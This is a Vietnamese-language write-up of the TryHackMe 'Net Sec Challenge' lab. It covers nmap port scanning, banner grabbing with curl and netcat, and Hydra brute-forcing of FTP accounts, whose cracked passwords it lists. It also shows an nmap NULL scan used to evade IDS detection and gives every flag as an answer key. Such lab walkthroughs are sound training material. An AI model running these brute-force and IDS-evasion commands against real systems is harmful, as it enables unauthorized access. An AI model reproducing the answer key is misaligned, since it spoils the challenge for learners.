# Net Sec Challenge -- TryHackMe Writeup

> **Platform:** TryHackMe
> **Module:** Network Security
> **Target:** `10.48.168.0` / `10.48.178.157`
> **Difficulty:** Easy
> **Date:** 2026-04-22

---

## Tổng quan

"Net Sec Challenge" là bài thử thách thuộc module Network Security trên TryHackMe. Mục tiêu là sử dụng các kỹ thuật port scanning, banner grabbing, credential brute-force và covert scanning để thu thập thông tin, khai thác dịch vụ, và tìm các flag ẩn trên máy chủ mục tiêu.

---

## Task 1: Reconnaissance -- Nmap Port Scanning

### Mục tiêu

Quét tất cả 65.535 cổng TCP trên target để xác định các dịch vụ đang chạy.

### Thực hiện

```bash
nmap -p- -T4 -v 10.48.168.0
```

| Tham số | Ý nghĩa |
|---------|---------|
| `-p-` | Quét tất cả 65.535 cổng TCP (thay vì chỉ top 1000 mặc định) |
| `-T4` | Tăng tốc độ quét (thang từ `-T0` cực chậm đến `-T5` cực nhanh) |
| `-v` | Verbose -- hiển thị chi tiết quá trình quét |

### Kết quả

```
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
8080/tcp  open  http-proxy
10021/tcp open  unknown
```

### Phân tích

Nmap phát hiện **6 cổng TCP mở**, bao gồm các dịch vụ SSH (22), HTTP (80), SMB (139, 445), HTTP Proxy (8080), và một dịch vụ "unknown" trên cổng 10021. Dịch vụ này thực chất là FTP chạy trên cổng tùy chỉnh, không phải cổng 21 mặc định.

| Câu hỏi | Đáp án |
|---------|--------|
| How many TCP ports are open? | **6** |
| What is the highest port number being open less than 10,000? | **8080** |
| There is an open port outside the common 1000 ports; it is above 10,000. What is it? | **10021** |

---

## Task 2: Banner Grabbing -- Tìm Flag trong Header

### 2.1 HTTP Server Header (Port 80)

**Câu hỏi:** *What is the flag hidden in the HTTP server header?*

**Thực hiện:**

```bash
curl -I 10.48.168.0:80
```

Lệnh `curl -I` gửi một HTTP HEAD request, chỉ lấy response headers mà không tải nội dung trang.

**Kết quả:**

```
HTTP/1.1 200 OK
Content-Type: text/html
Server: lighttpd THM{web_server_25352}
```

**Phân tích:** Header `Server` thông thường chỉ chứa tên web server (ví dụ: `lighttpd`), nhưng ở đây flag đã được gắn thêm vào cuối giá trị header.

> **Flag:** `THM{web_server_25352}`

---

### 2.2 SSH Server Header (Port 22)

**Câu hỏi:** *What is the flag hidden in the SSH server header?*

**Thực hiện:**

```bash
nc 10.48.168.0 22
```

Netcat mở kết nối TCP thô đến port 22. Server SSH tự động gửi banner string trước khi yêu cầu đăng nhập -- đây là hành vi chuẩn của giao thức SSH. Netcat chỉ mở kết nối raw, không thực hiện xác thực SSH.

**Kết quả:**

```
SSH-2.0-OpenSSH_8.2p1 THM{946219583339}
```

**Phân tích:** Banner SSH mặc định chỉ chứa phiên bản (OpenSSH_8.2p1), nhưng flag đã được nhúng trực tiếp vào banner string.

> **Flag:** `THM{946219583339}`

---

### 2.3 FTP Server Version (Port 10021)

**Câu hỏi:** *We have an FTP server listening on a nonstandard port. What is the version of the FTP server?*

**Thực hiện:**

```bash
nc 10.48.168.0 10021
```

**Kết quả:**

```
220 (vsFTPd 3.0.5)
```

**Phân tích:** FTP chuẩn chạy port 21, nhưng ở đây dịch vụ được cấu hình trên port 10021 (nonstandard). Banner FTP trả về mã `220` (service ready) kèm phiên bản `vsFTPd 3.0.5`.

> **Đáp án:** `vsftpd 3.0.5`

---

## Task 3: Brute Force FTP

**Câu hỏi:** *We learned two usernames using social engineering: eddie and quinn. What is the flag hidden in one of these two account files and accessible via FTP?*

### Mục tiêu

Sử dụng 2 username đã biết (`eddie` và `quinn`) để brute-force mật khẩu FTP trên port 10021.

### Thực hiện

```bash
hydra -l eddie -P /usr/share/wordlists/rockyou.txt -s 10021 ftp://10.48.168.0
hydra -l quinn -P /usr/share/wordlists/rockyou.txt -s 10021 ftp://10.48.168.0
```

| Tham số | Ý nghĩa |
|---------|---------|
| `-l eddie` | Username cố định cần thử |
| `-P rockyou.txt` | Danh sách ~14 triệu mật khẩu phổ biến |
| `-s 10021` | Port tùy chỉnh (không phải 21 mặc định) |
| `ftp://` | Giao thức tấn công |

### Kết quả

Hydra tìm được mật khẩu cho cả hai tài khoản:

| Username | Password |
|----------|----------|
| `eddie` | `jordan` |
| `quinn` | `andrea` |

### Lấy Flag

Đăng nhập FTP bằng tài khoản `quinn` và kiểm tra file:

```bash
ftp 10.48.168.0 10021
# Name: quinn
# Password: andrea
ftp> ls
-rw-rw-r--    1 1002     1002           18 Sep 20  2021 ftp_flag.txt
ftp> get ftp_flag.txt
ftp> quit
cat ftp_flag.txt
```

**Phân tích:** Account `eddie` không chứa file flag. Account `quinn` chứa file `ftp_flag.txt`. Lệnh `get` tải file về máy local, sau đó đọc nội dung bằng `cat`.

> **Flag:** `THM{321452667098}`

---

## Task 4: Covert Scanning -- Tránh IDS

**Câu hỏi:** *Browsing to http://10.48.178.157:8080 displays a small challenge that will give you a flag once you solve it. What is the flag?*

### Mục tiêu

Quét máy chủ `10.48.178.157` mà không bị IDS (Intrusion Detection System) phát hiện. Trang web tại `http://10.48.178.157:8080` hiển thị tỷ lệ phát hiện theo thời gian thực.

### Thực hiện

```bash
nmap -sN -Pn 10.48.178.157
```

| Tham số | Ý nghĩa |
|---------|---------|
| `-sN` | NULL scan -- gửi TCP packet không mang flag nào |
| `-Pn` | Bỏ qua bước ping, coi host luôn online |

### Tại sao NULL scan tránh được IDS?

| Loại scan | TCP Flags gửi | Mức độ phát hiện |
|-----------|---------------|-------------------|
| `-sT` (Connect) | SYN, SYN/ACK, ACK | Cao -- full TCP handshake, dễ bị ghi nhận |
| `-sS` (SYN) | SYN, SYN/ACK, RST | Trung bình -- half-open, một số IDS phát hiện được |
| `-sN` (NULL) | Không có flag nào | Thấp -- không match pattern giám sát của IDS |
| `-sF` (FIN) | FIN | Thấp -- tương tự NULL scan |
| `-sX` (Xmas) | FIN + PSH + URG | Thấp -- nhưng có thể bị phát hiện bởi IDS hiện đại |

**Cơ chế hoạt động của NULL scan:**
- Gửi packet TCP **trống** (không SYN, không ACK, không gì cả).
- Port đóng: server trả lời `RST`.
- Port mở: server **im lặng** (không trả lời).
- IDS thường giám sát pattern `SYN scan`, NULL scan không match pattern này nên đạt tỷ lệ phát hiện **0%**.

### Kết quả

Sau khi chạy NULL scan, trang web tại port 8080 hiển thị:

```
Exercise Complete! Task answer: THM{f7443f99}
```

> **Flag:** `THM{f7443f99}`

---

## Tổng hợp Flags

| # | Câu hỏi | Flag / Đáp án |
|---|---------|---------------|
| 1 | How many TCP ports are open? | **6** |
| 2 | What is the highest port number being open less than 10,000? | **8080** |
| 3 | There is an open port outside the common 1000 ports; it is above 10,000. What is it? | **10021** |
| 4 | What is the flag hidden in the HTTP server header? | `THM{web_server_25352}` |
| 5 | What is the flag hidden in the SSH server header? | `THM{946219583339}` |
| 6 | We have an FTP server listening on a nonstandard port. What is the version of the FTP server? | `vsftpd 3.0.5` |
| 7 | What is the flag hidden in one of these two account files and accessible via FTP? | `THM{321452667098}` |
| 8 | Browsing to http://10.48.178.157:8080 displays a challenge. What is the flag? | `THM{f7443f99}` |

---

*Writeup by: bachcp6 | TryHackMe: Net Sec Challenge | *
